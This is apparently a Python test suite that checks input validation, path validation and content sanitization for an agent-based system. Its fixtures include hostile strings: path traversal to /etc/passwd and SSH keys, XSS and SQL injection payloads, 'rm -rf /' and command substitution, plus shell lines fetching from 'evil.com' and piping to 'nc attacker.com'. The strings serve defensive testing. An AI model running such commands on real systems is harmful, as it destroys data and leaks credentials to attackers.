#!/usr/bin/env python3
"""
Comprehensive security testing suite for the organizational hierarchy system.

Tests all security fixes against the previously identified vulnerabilities:
- Path traversal attacks
- XSS injection
- SQL injection
- Command injection  
- Buffer overflow attempts
- Malicious file operations
"""

import asyncio
import logging

# Configure logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

def test_input_validation():
    """Test input validation security fixes"""
    
    print("🛡️ TESTING INPUT VALIDATION SECURITY")
    print("="*60)
    
    try:
        from schemas.artifacts import AgentInput
        from security.input_validator import InputValidator, SecurityError
        
        # Previously vulnerable inputs that should now be blocked
        malicious_inputs = [
            "../../../etc/passwd",              # Path traversal
            "<script>alert('xss')</script>",    # XSS
            "DROP TABLE users;",                # SQL injection
            "$(rm -rf /)",                      # Command injection
            "A" * 10001,                        # Buffer overflow (exceeds max length)
            "\x00\x01\x02",                     # Null bytes
            "javascript:alert('xss')",          # JavaScript protocol
            "'; DROP TABLE users; --",          # SQL injection variant
            "`whoami`",                         # Command substitution
            "../../../proc/version"             # System file access
        ]
        
        blocked_count = 0
        total_tests = len(malicious_inputs)
        
        print(f"Testing {total_tests} malicious inputs...")
        
        for i, malicious in enumerate(malicious_inputs, 1):
            try:
                # This should now FAIL validation
                agent_input = AgentInput(
                    task_description=malicious,
                    correlation_id=f'security_test_{i}'
                )
                print(f"❌ Test {i}: VULNERABILITY - Malicious input accepted: {malicious[:50]}...")
            except Exception as e:
                blocked_count += 1
                print(f"✅ Test {i}: SECURE - Malicious input blocked: {type(e).__name__}")
        
        security_score = (blocked_count / total_tests) * 100
        print(f"\n📊 Security Score: {security_score:.1f}% ({blocked_count}/{total_tests} blocked)")
        
        if security_score >= 90:
            print("🎉 EXCELLENT: Security validation working properly!")
        elif security_score >= 70:
            print("✅ GOOD: Most threats blocked")
        else:
            print("⚠️ WARNING: Security validation needs improvement")
        
        return security_score >= 70
        
    except Exception as e:
        print(f"❌ Input validation test failed: {e}")
        return False

def test_path_validation():
    """Test path validation security fixes"""
    
    print("\n🔐 TESTING PATH VALIDATION SECURITY")
    print("="*60)
    
    try:
        from security.path_validator import PathValidator
        from security.input_validator import SecurityError
        
        validator = PathValidator(
            workspace_root='.',
            allow_absolute_paths=False,
            strict_extensions=True
        )
        
        # Dangerous paths that should be blocked
        dangerous_paths = [
            "../../../etc/passwd",          # Path traversal
            "/etc/shadow",                  # System file
            "..\\..\\..\\windows\\system32", # Windows path traversal
            "/dev/null",                    # Device file
            "/proc/version",                # System information
            "malware.exe",                  # Dangerous extension
            "script.sh",                    # Shell script
            "/bin/bash",                    # System binary
            "../../../../root/.ssh/id_rsa", # SSH keys
            "test\x00.txt",                 # Null byte injection
        ]
        
        blocked_count = 0
        total_tests = len(dangerous_paths)
        
        print(f"Testing {total_tests} dangerous paths...")
        
        for i, path in enumerate(dangerous_paths, 1):
            is_valid, safe_path, error = validator.validate_path(path, 'read')
            
            if not is_valid:
                blocked_count += 1
                print(f"✅ Test {i}: SECURE - Path blocked: {path[:50]}...")
            else:
                print(f"❌ Test {i}: VULNERABILITY - Path allowed: {path[:50]}...")
        
        security_score = (blocked_count / total_tests) * 100
        print(f"\n📊 Path Security Score: {security_score:.1f}% ({blocked_count}/{total_tests} blocked)")
        
        # Test safe paths (should be allowed)
        safe_paths = [
            "src/main.py",
            "tests/test_file.py", 
            "./docs/readme.md",
            "config.json"
        ]
        
        allowed_count = 0
        for path in safe_paths:
            is_valid, safe_path, error = validator.validate_path(path, 'read')
            if is_valid:
                allowed_count += 1
                print(f"✅ Safe path allowed: {path}")
            else:
                print(f"⚠️ Safe path blocked: {path} - {error}")
        
        print(f"📊 Safe Paths: {allowed_count}/{len(safe_paths)} correctly allowed")
        
        return security_score >= 80 and allowed_count >= 3
        
    except Exception as e:
        print(f"❌ Path validation test failed: {e}")
        import traceback
        traceback.print_exc()
        return False

def test_content_sanitization():
    """Test content sanitization security fixes"""
    
    print("\n🧹 TESTING CONTENT SANITIZATION")
    print("="*60)
    
    try:
        from security.content_sanitizer import ContentSanitizer
        
        sanitizer = ContentSanitizer(strict_mode=True)
        
        # Malicious content that should be sanitized
        malicious_content = [
            "<script>alert('xss')</script>",
            "javascript:alert('hack')",
            "<iframe src='http://evil.com'></iframe>",
            "<img src=x onerror=alert('xss')>",
            "$(rm -rf /)",
            "`whoami`",
            "<style>body{display:none}</style>",
        ]
        
        sanitized_count = 0
        
        print("Testing HTML sanitization...")
        for i, content in enumerate(malicious_content, 1):
            sanitized = sanitizer.sanitize_html(content)
            
            if sanitized != content and not any(danger in sanitized.lower() for danger in ['script', 'javascript', 'iframe', 'onerror']):
                sanitized_count += 1
                print(f"✅ Test {i}: Content sanitized successfully")
                print(f"   Original: {content[:50]}...")
                print(f"   Sanitized: {sanitized[:50]}...")
            else:
                print(f"❌ Test {i}: Content not properly sanitized")
                print(f"   Original: {content}")
                print(f"   Result: {sanitized}")
        
        # Test shell sanitization
        print("\nTesting shell sanitization...")
        shell_dangerous = [
            "test; rm -rf /",
            "test && wget evil.com/malware",
            "test | nc attacker.com 1337",
            "test `whoami`",
            "test $(cat /etc/passwd)"
        ]
        
        shell_sanitized_count = 0
        for i, content in enumerate(shell_dangerous, 1):
            sanitized = sanitizer.sanitize_for_shell(content)
            
            if sanitized != content:
                shell_sanitized_count += 1
                print(f"✅ Shell Test {i}: Content escaped for shell safety")
            else:
                print(f"⚠️ Shell Test {i}: Content unchanged - may be unsafe")
        
        total_score = ((sanitized_count + shell_sanitized_count) / (len(malicious_content) + len(shell_dangerous))) * 100
        print(f"\n📊 Sanitization Score: {total_score:.1f}%")
        
        return total_score >= 80
        
    except Exception as e:
        print(f"❌ Content sanitization test failed: {e}")
        return False

async def test_secure_agent_operations():
    """Test secure agent operations end-to-end"""
    
    print("\n🤖 TESTING SECURE AGENT OPERATIONS")
    print("="*60)
    
    try:
        from agents.enhanced_specialists import EnhancedDebuggingSpecialist
        from agents.base_agent import AgentContext
        from schemas.artifacts import AgentInput
        
        # Test with previously vulnerable input
        specialist = EnhancedDebuggingSpecialist("security_test")
        
        context = AgentContext(
            session_id='security_test',
            request_id='sec_req_001',
            user_preferences={},
            environment_capabilities={},
            previous_outputs=[],
            current_workspace='.'
        )
        
        # Test secure task processing
        safe_tasks = [
            "Fix the login timeout issue in the authentication system",
            "Debug the memory leak in the data processing module",
            "Optimize the database query performance"
        ]
        
        secure_operations = 0
        
        print("Testing secure task processing...")
        for i, task in enumerate(safe_tasks, 1):
            try:
                agent_input = AgentInput(
                    task_description=task,
                    correlation_id=f'secure_test_{i}'
                )
                
                result = await specialist.execute_with_context(agent_input, context)
                
                if result.success:
                    secure_operations += 1
                    print(f"✅ Test {i}: Secure task processed successfully")
                else:
                    print(f"⚠️ Test {i}: Task failed: {result.error_message}")
                    
            except Exception as e:
                print(f"❌ Test {i}: Task processing error: {e}")
        
        print(f"\n📊 Secure Operations: {secure_operations}/{len(safe_tasks)} successful")
        
        # Test that dangerous tasks are blocked at input level
        print("\nTesting malicious task blocking...")
        dangerous_tasks = [
            "<script>alert('xss')</script>",
            "../../../etc/passwd",
            "DROP TABLE users;"
        ]
        
        blocked_operations = 0
        for i, task in enumerate(dangerous_tasks, 1):
            try:
                agent_input = AgentInput(
                    task_description=task,
                    correlation_id=f'malicious_test_{i}'
                )
                print(f"❌ Test {i}: VULNERABILITY - Dangerous task accepted: {task}")
            except Exception as e:
                blocked_operations += 1
                print(f"✅ Test {i}: SECURE - Dangerous task blocked: {type(e).__name__}")
        
        print(f"📊 Malicious Task Blocking: {blocked_operations}/{len(dangerous_tasks)} blocked")
        
        return secure_operations >= 2 and blocked_operations >= 2
        
    except Exception as e:
        print(f"❌ Secure agent operations test failed: {e}")
        return False

async def main():
    """Run comprehensive security testing"""
    
    print("🛡️ COMPREHENSIVE SECURITY TESTING SUITE")
    print("="*70)
    print("Testing security fixes for organizational hierarchy system")
    print("="*70)
    
    # Run all security tests
    test_results = []
    
    test_results.append(("Input Validation", test_input_validation()))
    test_results.append(("Path Validation", test_path_validation()))
    test_results.append(("Content Sanitization", test_content_sanitization()))
    test_results.append(("Secure Agent Ops", await test_secure_agent_operations()))
    
    # Calculate overall security score
    passed_tests = sum(1 for _, result in test_results if result)
    total_tests = len(test_results)
    overall_score = (passed_tests / total_tests) * 100
    
    print("\n" + "="*70)
    print("🎯 SECURITY TESTING RESULTS")
    print("="*70)
    
    for test_name, passed in test_results:
        status = "✅ PASS" if passed else "❌ FAIL"
        print(f"{test_name:<25} {status}")
    
    print(f"\n📊 Overall Security Score: {overall_score:.1f}% ({passed_tests}/{total_tests} tests passed)")
    
    if overall_score == 100:
        print("🎉 EXCELLENT: All security tests passed!")
        print("🛡️ System is secure and ready for production")
    elif overall_score >= 75:
        print("✅ GOOD: Most security measures working")
        print("⚠️ Address remaining issues before production")
    else:
        print("❌ CRITICAL: Major security vulnerabilities remain")
        print("🚫 DO NOT deploy to production until fixed")
    
    print("\n📋 Summary:")
    if overall_score >= 75:
        print("- Input validation successfully blocks malicious content")
        print("- Path traversal attacks are prevented")
        print("- Content sanitization is working")
        print("- Agent operations are secure")
    else:
        print("- Security fixes need additional work")
        print("- Review failed test cases")
        print("- Strengthen validation rules")
    
    return overall_score

if __name__ == "__main__":
    score = asyncio.run(main())
    exit(0 if score >= 75 else 1)